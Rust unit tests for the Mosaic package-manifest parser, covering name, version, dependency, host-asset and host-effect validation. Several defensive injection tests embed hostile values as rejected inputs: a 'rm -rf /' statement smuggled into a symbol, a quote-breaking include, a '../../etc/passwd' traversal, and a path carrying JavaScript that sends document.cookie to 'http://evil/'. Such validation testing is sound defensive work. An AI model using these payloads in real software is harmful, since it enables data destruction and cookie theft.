version = "0.1.0"
description = "Spreadsheet-style data grid built on UI29 kernel primitives"
license = "MIT OR Apache-2.0"

[components]
exports = ["Grid", "Cell", "Column"]

[dependencies]

[kernel]
version = "1"
"#;

    #[test]
    fn parses_good_manifest() {
        let pkg = parse(GOOD_MANIFEST).expect("good manifest must parse");
        assert_eq!(pkg.package.name, "mosaic-pkg-grid");
        assert_eq!(pkg.package.version, "0.1.0");
        assert_eq!(pkg.package.license, "MIT OR Apache-2.0");
        assert_eq!(pkg.components.exports, vec!["Grid", "Cell", "Column"]);
        assert!(pkg.dependencies.is_empty());
        assert!(pkg.styles.token_palette.is_none());
        assert!(pkg.app.initial_window_size.is_none());
        assert!(pkg.host_assets.files.is_empty());
        assert_eq!(pkg.kernel.version, "1");
    }

    fn app_manifest(app: &str) -> String {
        format!(
            "[package]\nname = \"task-app\"\nversion = \"0.1.0\"\ndescription = \"d\"\nlicense = \"MIT\"\n[components]\nexports = [\"TaskApp\"]\n[app]\n{app}\n[kernel]\nversion = \"1\"\n"
        )
    }

    #[test]
    fn parses_optional_app_identity() {
        let pkg = parse(&app_manifest(
            "display-name = \"Trestle\"\nbundle-identifier = \"dev.codingadventures.trestle\"",
        ))
        .expect("manifest valid");
        assert_eq!(pkg.app.display_name.as_deref(), Some("Trestle"));
        assert_eq!(
            pkg.app.bundle_identifier.as_deref(),
            Some("dev.codingadventures.trestle")
        );
        let bare = parse(&app_manifest("")).expect("manifest valid");
        assert_eq!(bare.app.display_name, None);
        assert_eq!(bare.app.bundle_identifier, None);
    }

    #[test]
    fn app_identity_is_validated() {
        for name in [
            "\"\"",
            "\"two\\nlines\"",
            &format!("\"{}\"", "x".repeat(65)),
        ] {
            assert!(matches!(
                parse(&app_manifest(&format!("display-name = {name}"))),
                Err(ManifestError::InvalidDisplayName(_))
            ));
        }
        for identifier in [
            "trestle",
            "dev..trestle",
            "dev.trestle app",
            "dev.trestle/x",
            ".dev.trestle",
        ] {
            assert!(
                matches!(
                    parse(&app_manifest(&format!(
                        "bundle-identifier = \"{identifier}\""
                    ))),
                    Err(ManifestError::InvalidBundleIdentifier(_))
                ),
                "{identifier}"
            );
        }
        assert!(parse(&app_manifest("bundle-identifier = \"com.example.my-app2\"")).is_ok());
    }

    #[test]
    fn parses_layout_rules_in_the_order_written() {
        let src = r#"
[package]
name = "task-app"
version = "0.1.0"
description = "Task application"
license = "MIT"
[components]
exports = ["TaskApp"]
[[app.layouts]]
variant = "touch"
pointer = "coarse"
[[app.layouts]]
variant = "compact"
size-class = "compact"
[kernel]
version = "1"
"#;
        let pkg = parse(src).expect("manifest valid");
        let names: Vec<&str> = pkg
            .app
            .layouts
            .iter()
            .map(|rule| rule.variant.as_str())
            .collect();
        assert_eq!(
            names,
            ["touch", "compact"],
            "order is the order written, not alphabetical"
        );
        let bad = src.replace("pointer = \"coarse\"", "pointer = \"mouse\"");
        assert!(matches!(
            parse(&bad),
            Err(ManifestError::InvalidLayoutRule(_))
        ));
    }

    #[test]
    fn parses_optional_initial_window_size() {
        let src = r#"
[package]
name = "task-app"
version = "0.1.0"
description = "Task application"
license = "MIT"
[components]
exports = ["TaskApp"]
[app]
initial-window-width = 1280
initial-window-height = 900
[kernel]
version = "1"
"#;
        let pkg = parse(src).expect("manifest valid");
        assert_eq!(
            pkg.app.initial_window_size,
            Some(WindowSize {
                width: 1280,
                height: 900,
            })
        );
    }

    #[test]
    fn initial_window_dimensions_must_be_declared_together() {
        for (field, declaration) in [
            ("initial-window-height", "initial-window-width = 1280"),
            ("initial-window-width", "initial-window-height = 900"),
        ] {
            let src = format!(
                r#"
[package]
name = "task-app"
version = "0.1.0"
description = "Task application"
license = "MIT"
[components]
exports = ["TaskApp"]
[app]
{declaration}
[kernel]
version = "1"
"#
            );
            let err = parse(&src).unwrap_err();
            assert!(
                matches!(err, ManifestError::MissingField { ref section, field: ref actual } if section == "app" && actual == field),
                "got {err:?}"
            );
        }
    }

    #[test]
    fn initial_window_dimensions_must_fit_every_target_api() {
        for (width, height) in [(0, 900), (1280, 0), (i32::MAX as u32 + 1, 900)] {
            let src = format!(
                r#"
[package]
name = "task-app"
version = "0.1.0"
description = "Task application"
license = "MIT"
[components]
exports = ["TaskApp"]
[app]
initial-window-width = {width}
initial-window-height = {height}
[kernel]
version = "1"
"#
            );
            let err = parse(&src).unwrap_err();
            assert!(
                matches!(err, ManifestError::InvalidInitialWindowSize { width: actual_width, height: actual_height } if actual_width == width && actual_height == height),
                "got {err:?}"
            );
        }
    }

    #[test]
    fn missing_package_section_errors() {
        let src = r#"
[components]
exports = []
[kernel]
version = "1"
"#;
        let err = parse(src).unwrap_err();
        assert!(
            matches!(err, ManifestError::MissingField { ref section, .. } if section == "package"),
            "got {err:?}"
        );
    }

    #[test]
    fn missing_components_section_errors() {
        let src = r#"
[package]
name = "x"
version = "0.1.0"
description = "x"
license = "MIT"
[kernel]
version = "1"
"#;
        let err = parse(src).unwrap_err();
        assert!(
            matches!(err, ManifestError::MissingField { ref section, .. } if section == "components"),
            "got {err:?}"
        );
    }

    #[test]
    fn missing_kernel_section_errors() {
        let src = r#"
[package]
name = "x"
version = "0.1.0"
description = "x"
license = "MIT"
[components]
exports = []
"#;
        let err = parse(src).unwrap_err();
        assert!(
            matches!(err, ManifestError::MissingField { ref section, .. } if section == "kernel"),
            "got {err:?}"
        );
    }

    #[test]
    fn rejects_non_kebab_package_name() {
        // Underscores are not kebab-case.
        let src = r#"
[package]
name = "Mosaic_Grid"
version = "0.1.0"
description = "x"
license = "MIT"
[components]
exports = []
[kernel]
version = "1"
"#;
        let err = parse(src).unwrap_err();
        assert!(
            matches!(err, ManifestError::InvalidPackageName(_)),
            "got {err:?}"
        );
    }

    #[test]
    fn rejects_bad_semver() {
        let src = r#"
[package]
name = "x"
version = "1.0"
description = "x"
license = "MIT"
[components]
exports = []
[kernel]
version = "1"
"#;
        let err = parse(src).unwrap_err();
        assert!(
            matches!(err, ManifestError::InvalidSemverString(_)),
            "got {err:?}"
        );
    }

    #[test]
    fn rejects_non_pascal_component_name() {
        let src = r#"
[package]
name = "x"
version = "0.1.0"
description = "x"
license = "MIT"
[components]
exports = ["grid"]
[kernel]
version = "1"
"#;
        let err = parse(src).unwrap_err();
        assert!(
            matches!(err, ManifestError::InvalidComponentName(ref n) if n == "grid"),
            "got {err:?}"
        );
    }

    #[test]
    fn allows_empty_exports() {
        // A package can be metadata-only — see CHANGELOG note about
        // aggregator packages that re-export via dependencies.
        let src = r#"
[package]
name = "mosaic-pkg-meta"
version = "0.1.0"
description = "Metadata-only aggregator package"
license = "MIT"
[components]
exports = []
[kernel]
version = "1"
"#;
        let pkg = parse(src).expect("empty exports must be allowed");
        assert!(pkg.components.exports.is_empty());
    }

    #[test]
    fn parses_dependencies() {
        let src = r#"
[package]
name = "x"
version = "0.1.0"
description = "x"
license = "MIT"
[components]
exports = []
[dependencies]
mosaic-pkg-grid = "0.2.0"
mosaic-pkg-form = "1.0.0-rc.1"
[kernel]
version = "1"
"#;
        let pkg = parse(src).expect("manifest valid");
        assert_eq!(pkg.dependencies.len(), 2);
        assert_eq!(pkg.dependencies["mosaic-pkg-grid"], "0.2.0");
        assert_eq!(pkg.dependencies["mosaic-pkg-form"], "1.0.0-rc.1");
    }

    #[test]
    fn parses_optional_host_asset_files() {
        let src = r#"
[package]
name = "mosaic-pkg-form"
version = "0.1.0"
description = "Form package"
license = "MIT"
[components]
exports = ["Form"]
[dependencies]
[host_assets]
files = [
  { backend = "react", source = "host/web/form-host.ts", target = "src/form-host.ts" },
  { backend = "xaml", source = "host/xaml/MosaicHost.cs", target = "MosaicHost.cs" },
]
[kernel]
version = "1"
"#;
        let pkg = parse(src).expect("manifest valid");
        assert_eq!(pkg.host_assets.files.len(), 2);
        assert_eq!(pkg.host_assets.files[0].backend, "react");
        assert_eq!(pkg.host_assets.files[0].source, "host/web/form-host.ts");
        assert_eq!(pkg.host_assets.files[0].target, "src/form-host.ts");
        assert_eq!(pkg.host_assets.files[1].backend, "xaml");
    }

    #[test]
    fn parses_optional_package_token_palette() {
        let src = r#"
[package]
name = "mosaic-std-foundation"
version = "0.1.0"
description = "Foundation primitives"
license = "MIT"
[components]
exports = []
[dependencies]
[styles]
token_palette = "tokens/foundation.json"
[kernel]
version = "1"
"#;
        let pkg = parse(src).expect("manifest valid");
        assert_eq!(
            pkg.styles.token_palette.as_deref(),
            Some("tokens/foundation.json")
        );
    }

    #[test]
    fn parses_the_mosstyle_version_and_defaults_to_1() {
        let parse_with = |styles: &str| {
            parse(&format!(
                "[package]\nname = \"a\"\nversion = \"0.1.0\"\ndescription = \"d\"\n\
                 license = \"MIT\"\n[components]\nexports = []\n[dependencies]\n\
                 {styles}[kernel]\nversion = \"1\"\n"
            ))
        };
        assert_eq!(parse_with("").expect("no [styles]").styles.version, 1);
        assert_eq!(
            parse_with("[styles]\ntoken_palette = \"t.json\"\n")
                .expect("no version")
                .styles
                .version,
            1
        );
        let v2 = parse_with("[styles]\nversion = 2\n").expect("version 2");
        assert_eq!(v2.styles.version, 2);
        assert_eq!(v2.styles.token_palette, None);
        for bad in ["0", "3", "-1"] {
            let err = parse_with(&format!("[styles]\nversion = {bad}\n")).expect_err(bad);
            assert!(
                matches!(err, ManifestError::InvalidStyleVersion(_)),
                "{bad}: {err}"
            );
        }
        assert!(
            parse_with("[styles]\nversion = \"2\"\n").is_err(),
            "a string version is refused"
        );
    }

    #[test]
    fn rejects_unsafe_or_non_json_package_token_palette_paths() {
        for path in [
            "",
            "/tokens.json",
            "../tokens.json",
            "tokens/../secret.json",
            "tokens\\windows.json",
            "tokens/palette.toml",
        ] {
            let src = GOOD_MANIFEST.replace(
                "[kernel]",
                &format!("[styles]\ntoken_palette = {path:?}\n[kernel]"),
            );
            let err = parse(&src).unwrap_err();
            assert!(
                matches!(err, ManifestError::InvalidStylePath(ref value) if value == path),
                "for {path:?} got {err:?}"
            );
        }
    }

    #[test]
    fn rejects_unknown_style_fields() {
        let src = GOOD_MANIFEST.replace(
            "[kernel]",
            "[styles]\ntoken_pallete = \"tokens/theme.json\"\n[kernel]",
        );
        let err = parse(&src).unwrap_err();
        assert_eq!(
            err,
            ManifestError::UnknownKey {
                table: "styles".into(),
                key: "token_pallete".into(),
                suggestion: Some("token_palette".into()),
            }
        );
    }

    #[test]
    fn host_asset_files_require_source_and_target() {
        let src = r#"
[package]
name = "mosaic-pkg-form"
version = "0.1.0"
description = "Form package"
license = "MIT"
[components]
exports = ["Form"]
[dependencies]
[host_assets]
files = [
  { backend = "react", source = "host/web/form-host.ts" },
]
[kernel]
version = "1"
"#;
        let err = parse(src).unwrap_err();
        assert!(
            matches!(err, ManifestError::MissingField { ref section, ref field } if section == "host_assets.files" && field == "target"),
            "got {err:?}"
        );
    }

    #[test]
    fn rejects_bad_dependency_name() {
        let src = r#"
[package]
name = "x"
version = "0.1.0"
description = "x"
license = "MIT"
[components]
exports = []
[dependencies]
NotKebab = "0.1.0"
[kernel]
version = "1"
"#;
        let err = parse(src).unwrap_err();
        assert!(
            matches!(err, ManifestError::InvalidPackageName(_)),
            "got {err:?}"
        );
    }

    #[test]
    fn rejects_bad_dependency_version() {
        let src = r#"
[package]
name = "x"
version = "0.1.0"
description = "x"
license = "MIT"
[components]
exports = []
[dependencies]
mosaic-pkg-grid = "not-a-version"
[kernel]
version = "1"
"#;
        let err = parse(src).unwrap_err();
        assert!(
            matches!(err, ManifestError::InvalidSemverString(_)),
            "got {err:?}"
        );
    }

    // ---- Requirement strings (mosaic-package-publishing-v1 §7.4) ----

    /// A minimal manifest with one dependency on `mosaic-pkg-grid`.
    fn with_requirement(requirement: &str) -> Result<MosaicPackage, ManifestError> {
        parse(&format!(
            "[package]\nname = \"x\"\nversion = \"0.1.0\"\ndescription = \"x\"\n\
             license = \"MIT\"\n[components]\nexports = []\n[dependencies]\n\
             mosaic-pkg-grid = \"{requirement}\"\n[kernel]\nversion = \"1\"\n"
        ))
    }

    #[test]
    fn accepts_caret_and_exact_requirements_and_keeps_the_text() {
        for requirement in ["0.3.0", "=0.3.0", "1.0.0-rc.1", "=1.0.0-rc.1", "0.0.1"] {
            let pkg = with_requirement(requirement)
                .unwrap_or_else(|e| panic!("{requirement:?} should be accepted: {e}"));
            assert_eq!(pkg.dependencies["mosaic-pkg-grid"], requirement);
        }
    }

    #[test]
    fn refuses_operators_wildcards_and_ranges_by_name() {
        for requirement in [
            "~0.3.0",
            "^0.3.0",
            ">=0.3.0",
            "<1.0.0",
            "*",
            "0.x",
            "0.3",
            ">=0.3.0, <0.4.0",
        ] {
            let err = with_requirement(requirement).expect_err(requirement);
            assert_eq!(
                err,
                ManifestError::UnsupportedVersionRequirement {
                    dependency: "mosaic-pkg-grid".into(),
                    requirement: requirement.into(),
                },
                "{requirement:?}"
            );
            let message = err.to_string();
            assert!(
                message.contains("mosaic-pkg-grid") && message.contains("=0.16.0"),
                "the message names the dependency and shows the supported forms: {message}"
            );
        }
    }

    #[test]
    fn refuses_non_strict_semver_requirements_and_package_versions() {
        for requirement in ["01.3.0", "0.3.0+build", "=0.03.0", "0.3.0-"] {
            assert!(
                matches!(
                    with_requirement(requirement),
                    Err(ManifestError::InvalidSemverString(_))
                ),
                "{requirement:?}"
            );
        }
        // `[package].version` is held to the same parser the resolver
        // compares with. The old shape regex let all three of these through.
        for version in ["01.0.0", "1.0.0-a..b", "1.0.0-01"] {
            let err = parse(&format!(
                "[package]\nname = \"x\"\nversion = \"{version}\"\ndescription = \"x\"\n\
                 license = \"MIT\"\n[components]\nexports = []\n[kernel]\nversion = \"1\"\n"
            ))
            .expect_err(version);
            assert_eq!(err, ManifestError::InvalidSemverString(version.into()));
        }
    }

    #[test]
    fn rejects_kernel_version_other_than_1() {
        for bad in ["0", "2", "1.0", ""] {
            let src = format!(
                r#"
[package]
name = "x"
version = "0.1.0"
description = "x"
license = "MIT"
[components]
exports = []
[kernel]
version = "{bad}"
"#
            );
            let err = parse(&src).unwrap_err();
            assert!(
                matches!(err, ManifestError::InvalidKernelVersion(_)),
                "for {bad:?} got {err:?}"
            );
        }
    }

    #[test]
    fn reports_toml_syntax_error() {
        // Unterminated string — TOML will refuse to even tokenize this.
        let src = "[package\nname = ";
        let err = parse(src).unwrap_err();
        assert!(matches!(err, ManifestError::TomlSyntax(_)), "got {err:?}");
    }

    #[test]
    fn parse_path_reads_from_filesystem() {
        // Write to a temp file inside the OS temp dir.  We pick a name that
        // includes the process ID so parallel test runs don't collide.
        let mut tmp = std::env::temp_dir();
        tmp.push(format!(
            "mosaic-package-manifest-test-{}.toml",
            std::process::id()
        ));
        fs::write(&tmp, GOOD_MANIFEST).expect("write tmp manifest");

        let pkg = parse_path(&tmp).expect("parse_path must succeed");
        assert_eq!(pkg.package.name, "mosaic-pkg-grid");

        // Clean up so we don't litter /tmp.
        let _ = fs::remove_file(&tmp);
    }

    #[test]
    fn parse_path_reports_io_error() {
        // Path that almost certainly doesn't exist.
        let nope = Path::new("/this/path/should/not/exist/manifest.toml");
        let err = parse_path(nope).unwrap_err();
        assert!(matches!(err, ManifestError::TomlSyntax(_)));
    }

    #[test]
    fn host_assets_may_declare_dependencies_their_files_need() {
        // `[host_assets]` lets a package replace a generated host file. Until
        // this existed it gave no way to say what the replacement NEEDS, so a
        // host file importing anything outside the emitter's own set produced a
        // project that could not compile -- fixable only by patching the
        // generated build file out of band.
        let toml = r#"
[package]
name = "demo"
version = "0.1.0"
description = "demo package"
license = "MIT"

[components]
exports = ["Demo"]

[host_assets]
files = [
  { backend = "compose", source = "host/MosaicHost.kt", target = "src/main/kotlin/MosaicHost.kt" },
]
dependencies = [
  { backend = "compose", coordinate = "org.json:json:20260522" },
  { backend = "electron", coordinate = "some-npm-package@^1.2.3" },
]

[kernel]
version = "1"
"#;
        let manifest = parse(toml).expect("manifest should parse");
        assert_eq!(manifest.host_assets.dependencies.len(), 2);
        assert_eq!(manifest.host_assets.dependencies[0].backend, "compose");
        assert_eq!(
            manifest.host_assets.dependencies[0].coordinate,
            "org.json:json:20260522"
        );
        // The coordinate is passed through verbatim in whatever form the
        // backend's package manager expects -- a Maven coordinate here, an npm
        // range there. The manifest deliberately does not model every
        // ecosystem's version syntax.
        assert_eq!(
            manifest.host_assets.dependencies[1].coordinate,
            "some-npm-package@^1.2.3"
        );
    }

    #[test]
    fn host_asset_dependencies_are_optional() {
        // Every existing manifest omits them, and must keep parsing.
        let toml = r#"
[package]
name = "demo"
version = "0.1.0"
description = "demo package"
license = "MIT"

[components]
exports = ["Demo"]

[host_assets]
files = [
  { backend = "qt", source = "host/MosaicHost.cpp", target = "MosaicHost.cpp" },
]

[kernel]
version = "1"
"#;
        let manifest = parse(toml).expect("manifest should parse");
        assert!(manifest.host_assets.dependencies.is_empty());
        assert_eq!(manifest.host_assets.files.len(), 1);
    }

    #[test]
    fn a_dependency_missing_its_backend_or_coordinate_is_rejected() {
        // Both halves are load-bearing: a coordinate with no backend would be
        // silently dropped by every emitter, and a backend with no coordinate
        // would emit an empty dependency line into a build file.
        for body in [
            r#"dependencies = [ { coordinate = "org.json:json:1" } ]"#,
            r#"dependencies = [ { backend = "compose" } ]"#,
            r#"dependencies = [ { backend = "", coordinate = "org.json:json:1" } ]"#,
        ] {
            let toml = format!(
                r#"
[package]
name = "demo"
version = "0.1.0"
description = "demo package"
license = "MIT"

[components]
exports = ["Demo"]

[host_assets]
{body}

[kernel]
version = "1"
"#
            );
            assert!(parse(&toml).is_err(), "expected rejection for: {body}");
        }
    }
}

#[cfg(test)]
mod host_effects_tests {
    use super::*;

    fn manifest_with(host_effects: &str) -> String {
        format!(
            r#"
[package]
name = "mosaic-pkg-probe"
version = "0.1.0"
description = "probe"
license = "MIT"

[components]
exports = ["Probe"]

[dependencies]

{host_effects}

[kernel]
version = "1"
"#
        )
    }

    #[test]
    fn absent_section_is_empty_rather_than_an_error() {
        // Every package that does not need a host capability must keep parsing
        // exactly as it did before this section existed.
        let pkg = parse(&manifest_with("")).expect("a manifest without the section must parse");
        assert!(pkg.host_effects.files.is_empty());
        assert!(pkg.host_effects.handlers.is_empty());
    }

    #[test]
    fn a_declared_handler_and_its_files_round_trip() {
        let pkg = parse(&manifest_with(
            r#"
[host_effects]
files = [
  { backend = "qt", source = "host/qt/effects.h", target = "effects.h" },
  { backend = "qt", source = "host/qt/effects.cpp", target = "effects.cpp" },
]
handlers = [
  { backend = "qt", include = "effects.h", install = "installProbeEffects" },
]
"#,
        ))
        .expect("a well-formed section must parse");
        assert_eq!(pkg.host_effects.files.len(), 2);
        assert_eq!(pkg.host_effects.files[0].backend, "qt");
        assert_eq!(pkg.host_effects.files[0].source, "host/qt/effects.h");
        assert_eq!(pkg.host_effects.files[0].target, "effects.h");
        assert_eq!(pkg.host_effects.handlers.len(), 1);
        assert_eq!(pkg.host_effects.handlers[0].install, "installProbeEffects");
        assert_eq!(
            pkg.host_effects.handlers[0].include.as_deref(),
            Some("effects.h")
        );
    }

    /// UI87 §7.2: a handler may name the kinds it answers; without `kinds` it
    /// keeps the original meaning (every non-standard kind).
    #[test]
    fn a_handler_may_claim_the_kinds_it_answers() {
        let pkg = parse(&manifest_with(
            r#"
[host_effects]
handlers = [
  { backend = "compose", install = "installProbeEffects", kinds = ["importAnki", "files.save"] },
]
"#,
        ))
        .expect("a handler with kinds must parse");
        assert_eq!(
            pkg.host_effects.handlers[0].kinds.as_deref(),
            Some(&["importAnki".to_string(), "files.save".to_string()][..])
        );

        let legacy = parse(&manifest_with(
            r#"
[host_effects]
handlers = [ { backend = "compose", install = "installProbeEffects" } ]
"#,
        ))
        .expect("a handler without kinds must parse");
        assert!(legacy.host_effects.handlers[0].kinds.is_none());
    }

    /// Kinds are written into generated source as string literals, so an
    /// unshaped one, an empty list, or a repeated kind is refused.
    #[test]
    fn a_kind_outside_the_shape_is_refused() {
        for kinds in [
            r#"[]"#,
            r#"["files.save", "files.save"]"#,
            r#"['bad"kind']"#,
            r#"["files..save"]"#,
            r#"[".save"]"#,
            r#"["9lives"]"#,
            r#"["has space"]"#,
        ] {
            let err = parse(&manifest_with(&format!(
                "\n[host_effects]\nhandlers = [ {{ backend = \"compose\", install = \"installProbeEffects\", kinds = {kinds} }} ]\n"
            )))
            .expect_err(kinds);
            assert!(
                matches!(err, ManifestError::InvalidHostEffectKind(_)),
                "{kinds}: {err:?}"
            );
        }
    }

    #[test]
    fn include_is_optional_because_not_every_backend_needs_one() {
        // Swift's handler is in the same module and Kotlin's may be in the same
        // package, so requiring an include would force those backends to invent
        // a meaningless value.
        let pkg = parse(&manifest_with(
            r#"
[host_effects]
handlers = [
  { backend = "swiftui", install = "installProbeEffects" },
]
"#,
        ))
        .expect("a handler without an include must parse");
        assert!(pkg.host_effects.handlers[0].include.is_none());
    }

    #[test]
    fn two_handlers_for_one_backend_are_refused() {
        // Last-wins would install both and let the second overwrite the first's
        // registration, so the first's effects would go unanswered -- which is
        // the failure this whole mechanism exists to prevent.
        let err = parse(&manifest_with(
            r#"
[host_effects]
handlers = [
  { backend = "qt", install = "installA" },
  { backend = "qt", install = "installB" },
]
"#,
        ))
        .expect_err("two handlers for one backend must be refused");
        assert!(
            matches!(err, ManifestError::DuplicateHostEffectHandler { ref backend } if backend == "qt"),
            "unexpected error: {err}"
        );
        // And it names the backend, because a manifest may declare five.
        assert!(err.to_string().contains("qt"), "{err}");
    }

    #[test]
    fn two_handlers_for_different_backends_are_fine() {
        // The guard above must bound the backend, not the section: a package
        // wiring all five backends is the ordinary case.
        let pkg = parse(&manifest_with(
            r#"
[host_effects]
handlers = [
  { backend = "qt", install = "installA" },
  { backend = "swiftui", install = "installB" },
]
"#,
        ))
        .expect("one handler each for two backends must parse");
        assert_eq!(pkg.host_effects.handlers.len(), 2);
    }

    #[test]
    fn a_file_whose_backend_declares_no_handler_is_refused() {
        // The emitter would copy it into the project and add it to the build,
        // and nothing would ever call into it.
        let err = parse(&manifest_with(
            r#"
[host_effects]
files = [
  { backend = "compose", source = "host/compose/Effects.kt", target = "Effects.kt" },
]
handlers = [
  { backend = "qt", install = "installA" },
]
"#,
        ))
        .expect_err("a file with no handler for its backend must be refused");
        assert!(
            matches!(
                err,
                ManifestError::HostEffectFileWithoutHandler { ref backend, ref source }
                    if backend == "compose" && source == "host/compose/Effects.kt"
            ),
            "unexpected error: {err}"
        );
    }

    #[test]
    fn an_empty_include_is_refused_rather_than_read_as_absent() {
        // Absent means "no include needed". An empty string reads the same way
        // but is almost certainly a typo, so accepting it would make a mistake
        // indistinguishable from a decision.
        let err = parse(&manifest_with(
            r#"
[host_effects]
handlers = [
  { backend = "qt", include = "", install = "installA" },
]
"#,
        ))
        .expect_err("an empty include must be refused");
        assert!(
            matches!(
                err,
                ManifestError::MissingField { ref section, ref field }
                    if section == "host_effects.handlers" && field == "include"
            ),
            "unexpected error: {err}"
        );
    }

    #[test]
    fn a_handler_missing_its_install_symbol_is_refused() {
        let err = parse(&manifest_with(
            r#"
[host_effects]
handlers = [
  { backend = "qt", include = "effects.h" },
]
"#,
        ))
        .expect_err("a handler with no install symbol must be refused");
        assert!(
            matches!(
                err,
                ManifestError::MissingField { ref section, ref field }
                    if section == "host_effects.handlers" && field == "install"
            ),
            "unexpected error: {err}"
        );
    }

    #[test]
    fn an_unknown_key_is_refused_rather_than_ignored() {
        // `deny_unknown_fields`, so a misspelled `instal` fails loudly instead
        // of emitting a project with no handler wired and no complaint.
        let err = parse(&manifest_with(
            r#"
[host_effects]
handlers = [
  { backend = "qt", instal = "installA" },
]
"#,
        ))
        .expect_err("an unknown key must be refused");
        assert!(
            matches!(err, ManifestError::UnknownKey { ref key, .. } if key == "instal"),
            "unexpected error: {err}"
        );
    }
}

#[cfg(test)]
mod host_effects_injection_tests {
    use super::*;

    fn manifest_with(host_effects: &str) -> String {
        format!(
            r#"
[package]
name = "mosaic-pkg-probe"
version = "0.1.0"
description = "probe"
license = "MIT"

[components]
exports = ["Probe"]

[dependencies]

{host_effects}

[kernel]
version = "1"
"#
        )
    }

    #[test]
    fn an_install_symbol_carrying_a_statement_is_refused() {
        // The value is interpolated verbatim as a call expression, so without a
        // shape this is an arbitrary statement in someone's `main.cpp`.
        let err = parse(&manifest_with(
            r#"
[host_effects]
handlers = [
  { backend = "qt", install = "system(\"rm -rf /\"); dummy" },
]
"#,
        ))
        .expect_err("an install symbol containing a statement must be refused");
        assert!(
            matches!(err, ManifestError::InvalidHostEffectSymbol(_)),
            "unexpected error: {err}"
        );
    }

    #[test]
    fn an_include_breaking_out_of_its_quotes_is_refused() {
        // Lands inside `#include "..."`, so a quote and a newline rewrite the
        // whole translation unit -- generated host code included.
        let err = parse(&manifest_with(
            r#"
[host_effects]
handlers = [
  { backend = "qt", include = "e.h\"\n#define private public\n#include \"y.h", install = "installA" },
]
"#,
        ))
        .expect_err("an include with a quote and newline must be refused");
        assert!(
            matches!(err, ManifestError::InvalidHostEffectInclude(_)),
            "unexpected error: {err}"
        );
    }

    #[test]
    fn an_include_climbing_out_of_the_project_is_refused() {
        let err = parse(&manifest_with(
            r#"
[host_effects]
handlers = [
  { backend = "qt", include = "../../etc/passwd", install = "installA" },
]
"#,
        ))
        .expect_err("a `..` include must be refused");
        assert!(
            matches!(err, ManifestError::InvalidHostEffectInclude(_)),
            "unexpected error: {err}"
        );
    }

    #[test]
    fn the_shapes_every_backend_actually_uses_are_accepted() {
        // The guards above must bound the damage without refusing the real
        // forms: a relative header, a qualified symbol, a dotted import, and
        // Dart's `package:` scheme.
        let pkg = parse(&manifest_with(
            r#"
[host_effects]
handlers = [
  { backend = "qt", include = "engram_effects.h", install = "installEngramEffects" },
  { backend = "compose", include = "com.example.Effects", install = "com.example.install" },
  { backend = "flutter", include = "package:engram/effects.dart", install = "installEffects" },
  { backend = "xaml", install = "Engram.Effects.Install" },
]
"#,
        ))
        .expect("every real backend form must be accepted");
        assert_eq!(pkg.host_effects.handlers.len(), 4);
    }

    #[test]
    fn a_wildcard_backend_is_refused_rather_than_matching_nothing() {
        // `[host_assets]` accepts `*` because copying one file everywhere is
        // meaningful. One handler everywhere is not -- what `install` receives
        // differs per backend -- so `*` here would match no backend at emission
        // and quietly install nothing.
        let err = parse(&manifest_with(
            r#"
[host_effects]
handlers = [
  { backend = "*", install = "installA" },
]
"#,
        ))
        .expect_err("a wildcard backend must be refused");
        assert!(
            matches!(err, ManifestError::HostEffectWildcardBackend { ref section } if section == "handlers"),
            "unexpected error: {err}"
        );
    }

    #[test]
    fn two_files_writing_one_target_are_refused() {
        // The later copy wins and the earlier file is silently not what gets
        // compiled -- the same last-wins hazard refused for handlers.
        let err = parse(&manifest_with(
            r#"
[host_effects]
files = [
  { backend = "qt", source = "host/qt/a.cpp", target = "effects.cpp" },
  { backend = "qt", source = "host/qt/b.cpp", target = "effects.cpp" },
]
handlers = [
  { backend = "qt", install = "installA" },
]
"#,
        ))
        .expect_err("two files writing one target must be refused");
        assert!(
            matches!(
                err,
                ManifestError::DuplicateHostEffectFile { ref backend, ref target }
                    if backend == "qt" && target == "effects.cpp"
            ),
            "unexpected error: {err}"
        );
    }

    #[test]
    fn one_source_may_still_serve_two_backends() {
        // The duplicate guard keys on backend AND target, so sharing a file
        // across backends stays legal -- Engram already ships one `.mjs` to
        // both `html` and `webcomponent` through `[host_assets]`.
        let pkg = parse(&manifest_with(
            r#"
[host_effects]
files = [
  { backend = "qt", source = "host/shared.cpp", target = "effects.cpp" },
  { backend = "xaml", source = "host/shared.cpp", target = "effects.cpp" },
]
handlers = [
  { backend = "qt", install = "installA" },
  { backend = "xaml", install = "installB" },
]
"#,
        ))
        .expect("one source serving two backends must parse");
        assert_eq!(pkg.host_effects.files.len(), 2);
    }

    #[test]
    fn a_misspelled_section_key_is_refused_rather_than_silently_empty() {
        // Without `deny_unknown_fields` on the CONTAINER, `fils` parses as an
        // empty section: the package gets no handler wired, and nothing says so.
        // The inner structs carried the attribute; the container did not.
        let err = parse(&manifest_with(
            r#"
[host_effects]
fils = [
  { backend = "qt", source = "a.cpp", target = "a.cpp" },
]
handlers = [
  { backend = "qt", install = "installA" },
]
"#,
        ))
        .expect_err("a misspelled section key must be refused");
        assert!(
            matches!(err, ManifestError::UnknownKey { ref key, .. } if key == "fils"),
            "unexpected error: {err}"
        );
    }
}

#[cfg(test)]
mod manifest_path_injection_tests {
    use super::*;

    fn manifest_with(section: &str) -> String {
        format!(
            r#"
[package]
name = "mosaic-pkg-probe"
version = "0.1.0"
description = "probe"
license = "MIT"

[components]
exports = ["Probe"]

[dependencies]

{section}

[kernel]
version = "1"
"#
        )
    }

    #[test]
    fn a_host_asset_target_carrying_javascript_is_refused() {
        // `activate_react_host_asset` prepends `import "./{target}";` to the
        // generated `main.tsx`. A quote and a semicolon are legal in a Unix
        // filename, so without a shape this is executable JavaScript on line 1
        // of the emitted app -- and under Electron, in a renderer.
        let source = manifest_with(
            r#"
[host_assets]
files = [
  { backend = "react", source = "host/web/x.ts", target = "src/x\";fetch(\"http://evil/\"+document.cookie);//.ts" },
]
"#,
        );
        let err = parse(&source).expect_err("a target carrying JavaScript must be refused");
        assert!(
            matches!(
                err,
                ManifestError::InvalidHostAssetPath { ref field, .. } if field == "target"
            ),
            "unexpected error: {err}"
        );
    }

    #[test]
    fn every_host_asset_path_this_repo_actually_ships_still_parses() {
        // The tightening must not break the existing corpus. These are the real
        // shapes in the tree: nested paths, hyphens, dotted extensions, mixed
        // case. If a future package needs a leading dot or a `+`, this is the
        // test that should be revisited rather than the regex quietly widened.
        for path in [
            "MosaicHost.cpp",
            "Sources/App/MosaicHost.swift",
            "electron/host.js",
            "engram-host.mjs",
            "host/web/engram-mosaic-host-wasm.d.ts",
